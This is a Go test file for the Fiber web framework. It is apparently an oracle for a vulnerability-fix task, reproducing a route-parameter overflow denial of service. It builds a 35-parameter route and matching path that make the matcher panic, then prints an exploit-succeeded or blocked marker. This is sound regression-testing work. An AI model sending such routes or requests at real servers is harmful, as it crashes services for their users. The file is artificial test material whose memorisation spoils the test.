package fiber

import (
	"fmt"
	"strings"
	"testing"
)

// PoC for CVE-2026-25882 / GHSA (Fiber route-parameter overflow DoS). DefaultCtx
// stores route parameter values in a fixed-size array `values [maxParams]string`
// (maxParams = 30). Route registration does not validate the parameter count, and
// routeParser.getMatch performs an unbounded write `params[paramsIterator] = path[:i]`
// in path.go. A route with more than 30 parameters therefore writes past the end of
// the 30-element array when a matching request is routed, panicking with
// "index out of range [30] with length 30" and crashing the server (remote DoS).
//
// We drive the vulnerable matcher directly: parse a 35-parameter route and match a
// 35-segment request path. On the unpatched base the 31st parameter write panics; a
// fixed version bounds the parameter count (or uses a growable store) and matches
// without panicking.
func TestPocOracleRouteParamOverflow(t *testing.T) {
	const n = 35 // > maxParams (30)

	var patternB, pathB strings.Builder
	patternB.WriteString("/test")
	pathB.WriteString("/test")
	for i := 1; i <= n; i++ {
		fmt.Fprintf(&patternB, "/:p%d", i)
		fmt.Fprintf(&pathB, "/v%d", i)
	}
	pattern := patternB.String()
	path := pathB.String()

	parser := parseRoute(pattern)

	panicked := false
	var panicMsg string
	func() {
		defer func() {
			if r := recover(); r != nil {
				panicked = true
				panicMsg = fmt.Sprintf("%v", r)
			}
		}()
		var params [maxParams]string
		// detectionPath == path (all-lowercase segments) for the default matcher.
		parser.getMatch(path, path, &params, false)
	}()

	if panicked {
		fmt.Printf("matching a %d-parameter route panicked: %s\n", n, panicMsg)
		fmt.Println("unbounded write past values[maxParams] on >30-param route -> remote DoS crash")
		fmt.Println("POC_EXPLOIT_SUCCEEDED")
		return
	}
	fmt.Printf("matched a %d-parameter route without panic -> parameter count bounded\n", n)
	fmt.Println("POC_BLOCKED")
}
